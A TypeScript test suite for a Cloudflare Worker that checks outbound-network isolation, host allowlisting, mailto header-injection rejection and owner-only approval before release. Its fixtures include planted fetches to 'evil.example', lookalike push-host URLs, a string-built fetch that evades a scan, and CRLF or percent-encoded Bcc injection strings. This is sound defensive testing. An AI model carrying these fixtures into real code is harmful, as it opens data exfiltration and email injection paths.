// I2: only src/effects.ts sends, through one fetch, and only to allowlisted hosts. Plus the release rules.
import { env, runInDurableObject } from "cloudflare:test";
import { afterEach, describe, expect, it, vi } from "vitest";
import { addAsk, approve, askHash, migrate } from "../src/db";
import { mailto, release, send } from "../src/effects";
import { takeOutside } from "./setup";

// Every way a Worker can reach the outside. A DO stub's `.fetch` and a handler's `async fetch(` are not.
// ponytail: a regex over the source with comments taken out, not a parser; fetch built from strings would
// slip past. Add an AST check (the TypeScript compiler API) if a lane ever needs dynamic code.
const OUTWARD = [
  /(?<![.\w])(?<!async\s+)fetch\b/g, // a call, or fetch handed on as a value
  /\b(?:globalThis|self)\s*\.\s*fetch\b/g,
  /cloudflare:sockets|cloudflare:email|\bEmailMessage\b|\bnew\s+WebSocket\b|\bsendBeacon\b/g,
];

// widget.ts is browser code, shipped as one template string: its fetch runs in the visitor's browser and
// calls this Worker, never the outside from the Worker. So the scan drops that string, and only that string;
// Worker code anywhere else in widget.ts is still scanned.
const BROWSER_STRING = /export const WIDGET = `[\s\S]*?`;/;

function sendSites(files: Record<string, string>): string[] {
  const sites: string[] = [];
  for (const [path, text] of Object.entries(files)) {
    const worker = path.endsWith("/widget.ts") ? text.replace(BROWSER_STRING, "") : text;
    const code = worker.replace(/\/\*[\s\S]*?\*\//g, "").replace(/(^|\s)\/\/.*$/gm, "$1");
    for (const re of OUTWARD) for (const m of code.matchAll(re)) sites.push(`${path}: ${m[0]}`);
  }
  return sites;
}

const src = import.meta.glob("../src/**/*.ts", { query: "?raw", import: "default", eager: true }) as Record<
  string,
  string
>;

describe("only effects.ts sends (I2)", () => {
  it("reads the source", () => {
    expect(Object.keys(src)).toContain("../src/effects.ts");
  });

  it("has exactly one call site, in effects.ts", () => {
    expect(sendSites(src)).toEqual(["../src/effects.ts: fetch"]);
  });

  it("finds a planted violation", () => {
    const planted = {
      ...src,
      "../src/sneak.ts": "export const f = () => fetch('https://evil.example/', { method: 'POST' });",
      "../src/sneak2.ts": "const g = globalThis.fetch; const h = fetch;",
      "../src/sneak3.ts": "import { connect } from 'cloudflare:sockets';",
    };
    expect(sendSites(planted).filter((s) => s.includes("sneak"))).toHaveLength(4);
  });

  it("drops only the widget's browser string: a Worker-side fetch in widget.ts is still found", () => {
    expect(sendSites({ "../src/widget.ts": src["../src/widget.ts"] })).toEqual([]);
    const planted = src["../src/widget.ts"] + "\nexport const leak = () => fetch('https://evil.example/');";
    expect(sendSites({ "../src/widget.ts": planted })).toEqual(["../src/widget.ts: fetch"]);
  });

  it("does not count a Durable Object stub or a fetch handler", () => {
    expect(sendSites({ "x.ts": "export default { async fetch(req) { return stub.fetch(req); } };" })).toEqual([]);
  });
});

describe("send() fetches only allowlisted https hosts, each with its one method (I2)", () => {
  afterEach(() => vi.restoreAllMocks());
  const ics = "https://calendar.example/secret.ics";
  const e = { SAGE_INTAKE_ICS_URL: ics };

  for (const [url, method, env] of [
    ["https://evil.example/x", "POST", e],
    ["http://web.push.apple.com/x", "POST", e],
    ["https://web.push.apple.com.evil.example/", "POST", e],
    ["https://evil.example/notify.windows.com", "POST", e],
    ["https://fcm.googleapis.com.evil.example/", "POST", e],
    ["https://evilpush.services.mozilla.com/", "POST", e],
    ["https://user@evil.example/", "POST", e],
    ["not a url", "POST", e],
    ["https://web.push.apple.com/x", "GET", e], // push services are POST only
    ["https://ntfy.sh/", "POST", e], // gone: Web Push replaced it
    ["https://calendar.example/secret.ics", "POST", e], // the ICS host is GET only
    ["https://calendar.example/secret.ics", "GET", {}], // no ICS URL set: its host is not allowed
    ["https://calendar.example/secret.ics", "GET", { SAGE_INTAKE_ICS_URL: "http://calendar.example/secret.ics" }],
  ] as const)
    it(`refuses ${method} ${url} (ICS ${JSON.stringify(env)}) and calls no fetch`, async () => {
      const spy = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
      await expect(send(env, url, { method })).rejects.toThrow();
      expect(spy).not.toHaveBeenCalled();
    });

  it("sends a POST to each push service once, and a GET to the ICS host from env once", async () => {
    const spy = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
    const pushes = ["https://web.push.apple.com/x", "https://fcm.googleapis.com/fcm/send/x",
      "https://updates.push.services.mozilla.com/wpush/v2/x", "https://wns2-bn3p.notify.windows.com/w/?token=x"];
    for (const p of pushes) await send(e, p, { method: "POST" });
    await send(e, ics, { method: "GET" });
    expect(spy).toHaveBeenCalledTimes(pushes.length + 1);
  });
});

describe("mailto()", () => {
  it("encodes the subject and body", () => {
    expect(mailto("ann@example.com", "Re: your ask", "a&b c")).toBe(
      "mailto:ann@example.com?subject=Re%3A%20your%20ask&body=a%26b%20c",
    );
  });

  it("refuses an address that could add headers or recipients", () => {
    for (const to of ["a@b.c?bcc=x@y.z", "a@b.c\r\nBcc: x@y.z", "a@b.c,x@y.z", "not-an-email", ""])
      expect(mailto(to, "s", "b")).toBeNull();
  });

  // Plan follow-up (review of effects.ts): a mail client decodes %XX in the address. So '%2C' is a comma (a
  // second recipient), '%0D%0A' a new header line, and '%3F' starts the query ("?bcc=").
  it("refuses a percent-encoded comma, header break or query in the address", () => {
    for (const to of ["a%2Cb@x.com", "a%0D%0ABcc%3Ae@x.com", "a%3Fbcc%3De@x.com"]) expect(mailto(to, "s", "b"), to).toBeNull();
    expect(mailto("ann.o+intake@example.com", "s", "b")).toMatch(/^mailto:ann\.o\+intake@example\.com\?/);
  });
});

describe("release() needs a fresh, unused owner approval of this exact draft", () => {
  const stub = () => env.INTAKE.get(env.INTAKE.idFromName("effects-test"));
  const ask = (id: string) => ({
    id,
    door: "visitor" as const,
    from: "Ann",
    contact: "ann@example.com",
    want: "a call",
    urgency: "normal" as const,
    createdAt: 0,
  });
  // The hash the owner page puts in its form: of what the owner saw (sender, contact, body, urgency, draft).
  const seen = (sql: SqlStorage, id: string) => askHash(sql.exec("SELECT * FROM asks WHERE id = ?", id).one());
  const outbox = (sql: SqlStorage, id: string) =>
    sql.exec("SELECT COUNT(*) AS n FROM outbox WHERE askId = ?", id).one().n;

  it("refuses with no approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r1"), "Yes, Tuesday works.");
      expect(await release(sql, "r1", "owner", 1000)).toBe(false);
      expect(outbox(sql, "r1")).toBe(0);
    }));

  it("refuses a visitor or an agent even with an approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r2"), "draft");
      expect(approve(sql, "r2", "send_email", await seen(sql, "r2"), 1000)).toBe(true);
      expect(await release(sql, "r2", "visitor", 1000)).toBe(false);
      expect(await release(sql, "r2", "agent", 1000)).toBe(false);
      expect(outbox(sql, "r2")).toBe(0);
    }));

  it("releases once for the owner, then never again", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r3"), "draft");
      expect(approve(sql, "r3", "send_email", await seen(sql, "r3"), 1000)).toBe(true);
      expect(approve(sql, "r3", "send_email", await seen(sql, "r3"), 1000)).toBe(false);
      expect(await release(sql, "r3", "owner", 1000)).toBe(true);
      expect(await release(sql, "r3", "owner", 1000)).toBe(false);
      expect(outbox(sql, "r3")).toBe(1);
    }));

  it("refuses after 24 h", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r4"), "draft");
      approve(sql, "r4", "send_email", await seen(sql, "r4"), 0);
      expect(await release(sql, "r4", "owner", 24 * 3600 * 1000 + 1)).toBe(false);
    }));

  it("refuses when the draft changed after the approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r5"), "the draft the owner saw");
      approve(sql, "r5", "send_email", await seen(sql, "r5"), 0);
      sql.exec("UPDATE asks SET draft = ? WHERE id = ?", "a different draft", "r5");
      expect(await release(sql, "r5", "owner", 1)).toBe(false);
    }));

  it("refuses when the sender, contact, body or urgency changed after the approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      for (const [i, col, value] of [[6, "sender", "Mallory"], [7, "contact", "eve@example.com"], [8, "body", "wire money"], [9, "urgency", "urgent"]] as const) {
        const id = `r${i}`;
        addAsk(sql, ask(id), "the draft the owner saw");
        approve(sql, id, "send_email", await seen(sql, id), 0);
        sql.exec(`UPDATE asks SET ${col} = ? WHERE id = ?`, value, id);
        expect(await release(sql, id, "owner", 1), col).toBe(false);
        expect(outbox(sql, id)).toBe(0);
      }
    }));
});

// Verify round 2: a disguised fetch (globalThis["fe" + "tch"]) passed the scan above. test/setup.ts catches it
// at run time, in every test.
describe("only send() fetches, at run time (I2)", () => {
  it("a fetch outside send() is caught, and send()'s own is not", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
    await globalThis[("fe" + "tch") as "fetch"]("https://web.push.apple.com/x", { method: "POST" });
    await send({}, "https://web.push.apple.com/x", { method: "POST" });
    expect(takeOutside()).toEqual(["https://web.push.apple.com/x"]);
  });
});
